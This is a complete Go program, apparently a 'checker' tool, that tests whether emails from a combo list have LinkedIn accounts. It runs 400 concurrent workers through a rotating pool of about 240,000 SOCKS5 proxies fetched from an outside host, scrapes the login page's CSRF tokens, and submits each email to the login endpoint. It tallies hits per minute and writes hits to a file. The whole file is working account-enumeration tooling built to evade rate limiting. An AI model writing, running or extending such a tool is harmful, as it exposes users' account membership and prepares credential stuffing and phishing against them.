package main

import (
	"bufio"
	"context"
	"errors"
	"fmt"
	"io"
	"math/rand/v2"
	"net"
	"net/http"
	"net/http/cookiejar"
	"net/url"
	"os"
	"os/signal"
	"path/filepath"
	"regexp"
	"sort"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"golang.org/x/net/proxy"
)

// ── constants ─────────────────────────────────────────────────────────────────

const (
	proxySourceURL     = "http://arachnet.cloud/socks?type=list" // ~5MB, ~240k proxies (varies)
	proxyRotateSeconds = 600
	maxProxyTries      = 5
	requestTimeout     = 4 * time.Second
	numWorkers         = 400
	inputFile          = "emails.txt"
)

// LinkedIn config — loaded from .env at startup.
var (
	loginGetURL      string
	loginPostURL     string
	defaultUA        string
	linkedinOrigin   string
	linkedinRedirect string
	hitMarker        string
	badMarker        string
)

func loadDotEnv(path string) {
	f, err := os.Open(path)
	if err != nil {
		return
	}
	defer f.Close()
	scanner := bufio.NewScanner(f)
	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		k, v, ok := strings.Cut(line, "=")
		if !ok {
			continue
		}
		_ = os.Setenv(strings.TrimSpace(k), strings.TrimSpace(v))
	}
}

func mustEnv(key string) string {
	if v := os.Getenv(key); v != "" {
		return v
	}
	fmt.Fprintf(os.Stderr, "missing required env var: %s (check .env file)\n", key)
	os.Exit(1)
	return ""
}

func loadEnvConfig() {
	loadDotEnv(".env")
	loginGetURL = mustEnv("LINKEDIN_LOGIN_GET_URL")
	loginPostURL = mustEnv("LINKEDIN_LOGIN_POST_URL")
	defaultUA = mustEnv("LINKEDIN_USER_AGENT")
	linkedinOrigin = mustEnv("LINKEDIN_ORIGIN")
	linkedinRedirect = mustEnv("LINKEDIN_REDIRECT_URI")
	hitMarker = mustEnv("LINKEDIN_HIT_MARKER")
	badMarker = mustEnv("LINKEDIN_BAD_MARKER")
}

// ── regex patterns (pre-compiled once, goroutine-safe) ────────────────────────

var (
	reCsrfTag = regexp.MustCompile(`(?is)<input\b[^>]*?\bname\s*=\s*["']csrfToken["'][^>]*/?>`)
	reAuthTag = regexp.MustCompile(`(?is)<input\b[^>]*?\bname\s*=\s*["']authUUID["'][^>]*/?>`)
	reAppTag  = regexp.MustCompile(`(?is)<input\b[^>]*?\bname\s*=\s*["']appToken["'][^>]*/?>`)
	reValue   = regexp.MustCompile(`(?i)\bvalue\s*=\s*["']([^"']*)["']`)
)

func extractInputValue(html, name string) string {
	var tagRe *regexp.Regexp
	switch name {
	case "csrfToken":
		tagRe = reCsrfTag
	case "authUUID":
		tagRe = reAuthTag
	case "appToken":
		tagRe = reAppTag
	default:
		tagRe = regexp.MustCompile(`(?is)<input\b[^>]*?\bname\s*=\s*["']` + regexp.QuoteMeta(name) + `["'][^>]*/?>`)
	}
	tag := tagRe.FindString(html)
	if tag == "" {
		return ""
	}
	m := reValue.FindStringSubmatch(tag)
	if m == nil {
		return ""
	}
	return m[1]
}

// ── proxy pool (lock-free swap via atomic.Pointer) ────────────────────────────

type proxyPool struct {
	ptr        atomic.Pointer[[]string]
	count      atomic.Int64
	lastUpdate atomic.Int64 // unix seconds
}

func (p *proxyPool) swap(list []string) {
	p.ptr.Store(&list)
	p.count.Store(int64(len(list)))
	p.lastUpdate.Store(time.Now().Unix())
}

func (p *proxyPool) pick() string {
	ptr := p.ptr.Load()
	if ptr == nil {
		return ""
	}
	list := *ptr
	if len(list) == 0 {
		return ""
	}
	return list[rand.IntN(len(list))]
}

func isDigits(s string) bool {
	if len(s) == 0 {
		return false
	}
	for _, c := range s {
		if c < '0' || c > '9' {
			return false
		}
	}
	return true
}

func parseProxy(raw string) string {
	s := strings.TrimSpace(raw)
	for _, prefix := range []string{"http://", "https://", "socks4://", "socks5://"} {
		if strings.HasPrefix(s, prefix) {
			s = s[len(prefix):]
			break
		}
	}
	var user, pw, ip, port string
	if idx := strings.LastIndex(s, "@"); idx >= 0 {
		auth, server := s[:idx], s[idx+1:]
		if ci := strings.Index(auth, ":"); ci >= 0 {
			user, pw = auth[:ci], auth[ci+1:]
		} else {
			return ""
		}
		if ci := strings.LastIndex(server, ":"); ci >= 0 {
			ip, port = server[:ci], server[ci+1:]
		} else {
			return ""
		}
	} else {
		parts := strings.Split(s, ":")
		switch len(parts) {
		case 2:
			ip, port = parts[0], parts[1]
		case 4:
			if isDigits(parts[1]) {
				ip, port, user, pw = parts[0], parts[1], parts[2], parts[3]
			} else {
				user, pw, ip, port = parts[0], parts[1], parts[2], parts[3]
			}
		default:
			return ""
		}
	}
	if ip == "" || !isDigits(port) {
		return ""
	}
	auth := ""
	if user != "" && pw != "" {
		auth = user + ":" + pw + "@"
	}
	return "socks5://" + auth + ip + ":" + port
}

func buildPool(lines []string) []string {
	seen := make(map[string]struct{}, len(lines))
	result := make([]string, 0, len(lines))
	for _, raw := range lines {
		u := parseProxy(raw)
		if u == "" {
			continue
		}
		if _, ok := seen[u]; !ok {
			seen[u] = struct{}{}
			result = append(result, u)
		}
	}
	return result
}

// ── http client (new per proxy attempt, fresh cookie jar) ─────────────────────

func makeClient(proxyURL string) *http.Client {
	transport := &http.Transport{
		MaxIdleConns:    1,
		IdleConnTimeout: 10 * time.Second,
	}
	if proxyURL != "" {
		u, err := url.Parse(proxyURL)
		if err == nil {
			var auth *proxy.Auth
			if u.User != nil {
				pw, _ := u.User.Password()
				auth = &proxy.Auth{User: u.User.Username(), Password: pw}
			}
			if dialer, err := proxy.SOCKS5("tcp", u.Host, auth, proxy.Direct); err == nil {
				if cd, ok := dialer.(proxy.ContextDialer); ok {
					transport.DialContext = cd.DialContext
				} else {
					transport.DialContext = func(_ context.Context, network, addr string) (net.Conn, error) {
						return dialer.Dial(network, addr)
					}
				}
			}
		}
	}
	jar, _ := cookiejar.New(nil)
	return &http.Client{
		Transport: transport,
		Jar:       jar,
		Timeout:   requestTimeout,
	}
}

// ── stats (all counters are lock-free atomics) ────────────────────────────────

type stats struct {
	total, checked, hit, bad, retry, inFlight atomic.Int64
	startTime                                 time.Time
	errCounts                                 sync.Map // string -> *atomic.Int64
}

func (s *stats) recordError(key string) {
	v, _ := s.errCounts.LoadOrStore(key, new(atomic.Int64))
	v.(*atomic.Int64).Add(1)
}

func (s *stats) topError() (string, int64) {
	var topKey string
	var topVal int64
	s.errCounts.Range(func(k, v any) bool {
		n := v.(*atomic.Int64).Load()
		if n > topVal {
			topVal = n
			topKey = k.(string)
		}
		return true
	})
	return topKey, topVal
}

// ── file writer ───────────────────────────────────────────────────────────────

type fileWriter struct {
	mu sync.Mutex
	f  *os.File
}

func newFileWriter(path string) (*fileWriter, error) {
	f, err := os.OpenFile(path, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0o644)
	if err != nil {
		return nil, err
	}
	return &fileWriter{f: f}, nil
}

func (fw *fileWriter) write(line string) {
	fw.mu.Lock()
	_, _ = fmt.Fprintln(fw.f, line)
	fw.mu.Unlock()
}

func (fw *fileWriter) close() { _ = fw.f.Close() }

// ── output helpers ────────────────────────────────────────────────────────────

func logLine(msg string) {
	fmt.Printf("\r\033[K%s\n", msg)
}

func formatDuration(d time.Duration) string {
	if d < 0 {
		d = 0
	}
	h := int(d.Hours())
	m := int(d.Minutes()) % 60
	s := int(d.Seconds()) % 60
	return fmt.Sprintf("%02d:%02d:%02d", h, m, s)
}

// ── stats printer ─────────────────────────────────────────────────────────────

func statsPrinter(ctx context.Context, st *stats, pool *proxyPool) {
	var lastProcessed int64
	lastTime := time.Now()

	ticker := time.NewTicker(time.Second)
	defer ticker.Stop()

	for {
		select {
		case <-ctx.Done():
			return
		case <-ticker.C:
		}

		now := time.Now()
		elapsed := now.Sub(st.startTime)
		if elapsed < time.Millisecond {
			elapsed = time.Millisecond
		}

		checked := st.checked.Load()
		retry := st.retry.Load()
		processed := checked + retry

		avgCPM := int(float64(processed) / elapsed.Seconds() * 60)

		dt := now.Sub(lastTime).Seconds()
		if dt < 0.001 {
			dt = 0.001
		}
		liveCPM := int(float64(processed-lastProcessed) / dt * 60)
		lastProcessed = processed
		lastTime = now

		total := st.total.Load()
		remaining := total - processed
		if remaining < 0 {
			remaining = 0
		}
		var eta time.Duration
		if liveCPM > 0 {
			eta = time.Duration(float64(remaining)/float64(liveCPM)*60) * time.Second
		}

		hit := st.hit.Load()
		bad := st.bad.Load()
		var hitRate float64
		if checked > 0 {
			hitRate = float64(hit) / float64(checked) * 100
		}

		proxyAge := now.Unix() - pool.lastUpdate.Load()
		errKey, errVal := st.topError()
		errStr := ""
		if errKey != "" {
			errStr = fmt.Sprintf(" \033[91mERR:%sx%d\033[0m", errKey, errVal)
		}

		fmt.Printf(
			"\r\033[K[%s] T:%d P:%d \033[92mH:%d\033[0m \033[91mB:%d\033[0m \033[93mR:%d\033[0m IF:%d CPM:%d/%d Hit%%:%.1f ETA:%s \033[96mPx:%d(%ds)\033[0m%s",
			formatDuration(elapsed),
			total, processed,
			hit, bad, retry,
			st.inFlight.Load(),
			liveCPM, avgCPM,
			hitRate,
			formatDuration(eta),
			pool.count.Load(), proxyAge,
			errStr,
		)
	}
}

// ── proxy rotator ─────────────────────────────────────────────────────────────

func proxyRotator(ctx context.Context, pool *proxyPool) {
	client := &http.Client{Timeout: 30 * time.Second}
	for {
		select {
		case <-ctx.Done():
			return
		case <-time.After(proxyRotateSeconds * time.Second):
		}

		req, err := http.NewRequestWithContext(ctx, http.MethodGet, proxySourceURL, nil)
		if err != nil {
			continue
		}
		resp, err := client.Do(req)
		if err != nil {
			if ctx.Err() == nil {
				logLine(fmt.Sprintf("[PROXY] fetch error: %v", err))
			}
			continue
		}
		body, _ := io.ReadAll(io.LimitReader(resp.Body, 5<<20))
		_ = resp.Body.Close()

		var lines []string
		for _, l := range strings.Split(string(body), "\n") {
			if l = strings.TrimSpace(l); l != "" {
				lines = append(lines, l)
			}
		}
		newPool := buildPool(lines)
		if len(newPool) > 0 {
			pool.swap(newPool)
			logLine(fmt.Sprintf("[PROXY] %d fetched -> %d unique", len(lines), len(newPool)))
		}
	}
}

// ── check logic ───────────────────────────────────────────────────────────────

type result int

const (
	resultHit result = iota
	resultBad
	resultRetry
)

func classifyError(err error) string {
	var urlErr *url.Error
	if errors.As(err, &urlErr) {
		if urlErr.Timeout() {
			return "Timeout"
		}
		return "ProxyError"
	}
	return "NetworkError"
}

func doCheck(ctx context.Context, email string, pool *proxyPool, st *stats) result {
	for range maxProxyTries {
		if ctx.Err() != nil {
			return resultRetry
		}

		client := makeClient(pool.pick())

		// GET: fetch login page, extract CSRF/auth tokens
		req, _ := http.NewRequestWithContext(ctx, http.MethodGet, loginGetURL, nil)
		req.Header.Set("User-Agent", defaultUA)
		req.Header.Set("Accept", "*/*")

		resp, err := client.Do(req)
		if err != nil {
			st.recordError(classifyError(err))
			continue
		}
		html, err := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
		_ = resp.Body.Close()
		if err != nil || resp.StatusCode >= 400 {
			st.recordError("HTTPError")
			continue
		}

		htmlStr := string(html)
		csrfToken := extractInputValue(htmlStr, "csrfToken")
		authUUID := extractInputValue(htmlStr, "authUUID")
		appToken := extractInputValue(htmlStr, "appToken")
		if csrfToken == "" || authUUID == "" || appToken == "" {
			st.recordError("NoToken")
			continue
		}

		// POST: submit email for account existence check
		form := url.Values{
			"csrfToken": {csrfToken},
			"email":     {email},
			"redirect":  {linkedinRedirect},
			"appToken":  {appToken},
			"authUUID":  {authUUID},
		}
		req2, _ := http.NewRequestWithContext(ctx, http.MethodPost, loginPostURL, strings.NewReader(form.Encode()))
		req2.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		req2.Header.Set("User-Agent", defaultUA)
		req2.Header.Set("Origin", linkedinOrigin)
		req2.Header.Set("Referer", loginGetURL)

		resp2, err := client.Do(req2)
		if err != nil {
			st.recordError(classifyError(err))
			continue
		}
		body, err := io.ReadAll(io.LimitReader(resp2.Body, 1<<20))
		_ = resp2.Body.Close()
		if err != nil || resp2.StatusCode >= 400 {
			st.recordError("HTTPError")
			continue
		}

		bodyStr := string(body)
		switch {
		case strings.Contains(bodyStr, hitMarker):
			return resultHit
		case strings.Contains(bodyStr, badMarker):
			return resultBad
		default:
			st.recordError("AmbiguousResponse")
		}
	}
	return resultRetry
}

// writers index matches result constant: 0=hit, 1=bad, 2=retry
func checkAccount(ctx context.Context, line string, pool *proxyPool, st *stats, writers [3]*fileWriter) {
	if ctx.Err() != nil {
		return
	}
	parts := strings.SplitN(strings.TrimSpace(line), ":", 2)
	if len(parts) == 0 || parts[0] == "" {
		return
	}

	st.inFlight.Add(1)
	r := doCheck(ctx, parts[0], pool, st)
	st.inFlight.Add(-1)

	switch r {
	case resultHit:
		st.hit.Add(1)
		st.checked.Add(1)
		writers[resultHit].write(line)
		logLine(fmt.Sprintf("\033[92mHIT | %s\033[0m", line))
	case resultBad:
		st.bad.Add(1)
		st.checked.Add(1)
		writers[resultBad].write(line)
	case resultRetry:
		st.retry.Add(1)
		writers[resultRetry].write(line)
	}
}

// ── helpers ───────────────────────────────────────────────────────────────────

func loadAccounts(path string) ([]string, error) {
	f, err := os.Open(path)
	if err != nil {
		return nil, err
	}
	defer f.Close()
	var accounts []string
	sc := bufio.NewScanner(f)
	sc.Buffer(make([]byte, 64*1024), 1024*1024)
	for sc.Scan() {
		if line := strings.TrimSpace(sc.Text()); line != "" {
			accounts = append(accounts, line)
		}
	}
	if err := sc.Err(); err != nil {
		return nil, err
	}
	return accounts, nil
}

func initProxyPool(ctx context.Context) (*proxyPool, error) {
	pool := &proxyPool{}
	client := &http.Client{Timeout: 30 * time.Second}
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, proxySourceURL, nil)
	if err != nil {
		return nil, err
	}
	resp, err := client.Do(req)
	if err != nil {
		return nil, fmt.Errorf("fetch proxies: %w", err)
	}
	body, _ := io.ReadAll(io.LimitReader(resp.Body, 5<<20))
	_ = resp.Body.Close()
	var lines []string
	for _, l := range strings.Split(string(body), "\n") {
		if l = strings.TrimSpace(l); l != "" {
			lines = append(lines, l)
		}
	}
	list := buildPool(lines)
	if len(list) == 0 {
		return nil, errors.New("no valid proxies parsed from source")
	}
	pool.swap(list)
	return pool, nil
}

// ── pipeline (callable from CLI or telegram bot) ──────────────────────────────

type errEntry struct {
	Key string
	Val int64
}

type runSummary struct {
	Total, Checked, Hit, Bad, Retry int64
	Elapsed                         time.Duration
	AvgCPM                          int
	TopErrors                       []errEntry
	ResultsDir                      string
	HitPath, BadPath, RetryPath     string
}

// runCheck executes the LinkedIn check pipeline against the given accounts list,
// writing results into resultsDir. The provided stats is updated in-place
// (caller may inspect it concurrently for live progress, e.g. /status).
// If statsToStdout is true, a live ANSI progress line is printed (terminal only).
func runCheck(ctx context.Context, pool *proxyPool, accounts []string, resultsDir string, st *stats, statsToStdout bool) (*runSummary, error) {
	if len(accounts) == 0 {
		return nil, errors.New("no accounts to process")
	}
	if st == nil {
		st = &stats{}
	}
	if err := os.MkdirAll(resultsDir, 0o755); err != nil {
		return nil, fmt.Errorf("create results dir: %w", err)
	}

	fileNames := [3]string{"hit.txt", "bad.txt", "retry.txt"}
	var writers [3]*fileWriter
	for i, name := range fileNames {
		w, err := newFileWriter(filepath.Join(resultsDir, name))
		if err != nil {
			for j := 0; j < i; j++ {
				writers[j].close()
			}
			return nil, fmt.Errorf("open %s: %w", name, err)
		}
		writers[i] = w
	}
	defer func() {
		for _, w := range writers {
			w.close()
		}
	}()

	st.startTime = time.Now()
	st.total.Store(int64(len(accounts)))

	if statsToStdout {
		printerCtx, stopPrinter := context.WithCancel(ctx)
		defer stopPrinter()
		go statsPrinter(printerCtx, st, pool)
	}

	workCh := make(chan string, numWorkers*2)
	var wg sync.WaitGroup
	for range numWorkers {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for line := range workCh {
				checkAccount(ctx, line, pool, st, writers)
			}
		}()
	}

	for _, line := range accounts {
		if ctx.Err() != nil {
			break
		}
		workCh <- line
	}
	close(workCh)
	wg.Wait()

	elapsed := time.Since(st.startTime)
	checked := st.checked.Load()
	retry := st.retry.Load()
	processed := checked + retry
	avgCPM := 0
	if elapsed > 0 {
		avgCPM = int(float64(processed) / elapsed.Seconds() * 60)
	}

	var errs []errEntry
	st.errCounts.Range(func(k, v any) bool {
		errs = append(errs, errEntry{k.(string), v.(*atomic.Int64).Load()})
		return true
	})
	sort.Slice(errs, func(i, j int) bool { return errs[i].Val > errs[j].Val })
	if len(errs) > 5 {
		errs = errs[:5]
	}

	return &runSummary{
		Total:      st.total.Load(),
		Checked:    checked,
		Hit:        st.hit.Load(),
		Bad:        st.bad.Load(),
		Retry:      retry,
		Elapsed:    elapsed,
		AvgCPM:     avgCPM,
		TopErrors:  errs,
		ResultsDir: resultsDir,
		HitPath:    filepath.Join(resultsDir, "hit.txt"),
		BadPath:    filepath.Join(resultsDir, "bad.txt"),
		RetryPath:  filepath.Join(resultsDir, "retry.txt"),
	}, nil
}

// ── main ──────────────────────────────────────────────────────────────────────

func main() {
	ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt)
	defer stop()

	loadEnvConfig()

	args := os.Args[1:]

	// Parse -proxy flag (optional single proxy to use instead of remote fetch)
	var singleProxy string
	filtered := args[:0]
	for i := 0; i < len(args); i++ {
		if (args[i] == "-proxy" || args[i] == "--proxy") && i+1 < len(args) {
			singleProxy = args[i+1]
			i++
		} else {
			filtered = append(filtered, args[i])
		}
	}
	args = filtered

	isBot := len(args) > 0 && args[0] == "bot"

	var pool *proxyPool
	if singleProxy != "" {
		p := parseProxy(singleProxy)
		if p == "" {
			fmt.Fprintf(os.Stderr, "invalid proxy format: %s\n", singleProxy)
			os.Exit(1)
		}
		pool = &proxyPool{}
		pool.swap([]string{p})
		fmt.Printf("Pool ready: 1 proxy (manual)\n")
	} else {
		fmt.Println("Fetching proxies...")
		var err error
		pool, err = initProxyPool(ctx)
		if err != nil {
			fmt.Fprintln(os.Stderr, err)
			os.Exit(1)
		}
		fmt.Printf("Pool ready: %d proxies\n", pool.count.Load())
		go proxyRotator(ctx, pool)
	}

	if isBot {
		runBot(ctx, pool)
		return
	}

	// CLI mode
	inputPath := inputFile
	if len(args) > 0 {
		inputPath = args[0]
	}
	accounts, err := loadAccounts(inputPath)
	if err != nil {
		fmt.Fprintf(os.Stderr, "Cannot read input %s: %v\n", inputPath, err)
		os.Exit(1)
	}
	if len(accounts) == 0 {
		fmt.Fprintln(os.Stderr, "Input file is empty.")
		os.Exit(1)
	}

	resultsDir := filepath.Join("results", time.Now().Format("20060102_150405"))
	fmt.Printf("Loaded %d accounts | Results: %s\n", len(accounts), resultsDir)
	fmt.Printf("Workers: %d | Proxy tries/account: %d | Rotate: %ds\n\n",
		numWorkers, maxProxyTries, proxyRotateSeconds)

	st := &stats{}
	sum, err := runCheck(ctx, pool, accounts, resultsDir, st, true)
	if err != nil {
		fmt.Fprintln(os.Stderr, err)
		os.Exit(1)
	}
	stop() // cancel context, stops background goroutines

	fmt.Printf("\n\n=== DONE ===\n")
	fmt.Printf("Total: %d | Checked: %d | Hit: %d | Bad: %d | Retry: %d\n",
		sum.Total, sum.Checked, sum.Hit, sum.Bad, sum.Retry)
	fmt.Printf("Elapsed: %s | Avg CPM: %d\n", formatDuration(sum.Elapsed), sum.AvgCPM)
	if len(sum.TopErrors) > 0 {
		parts := make([]string, 0, len(sum.TopErrors))
		for _, e := range sum.TopErrors {
			parts = append(parts, fmt.Sprintf("%sx%d", e.Key, e.Val))
		}
		fmt.Printf("Errors: %s\n", strings.Join(parts, " | "))
	}
	fmt.Printf("Results: %s\n", sum.ResultsDir)
}
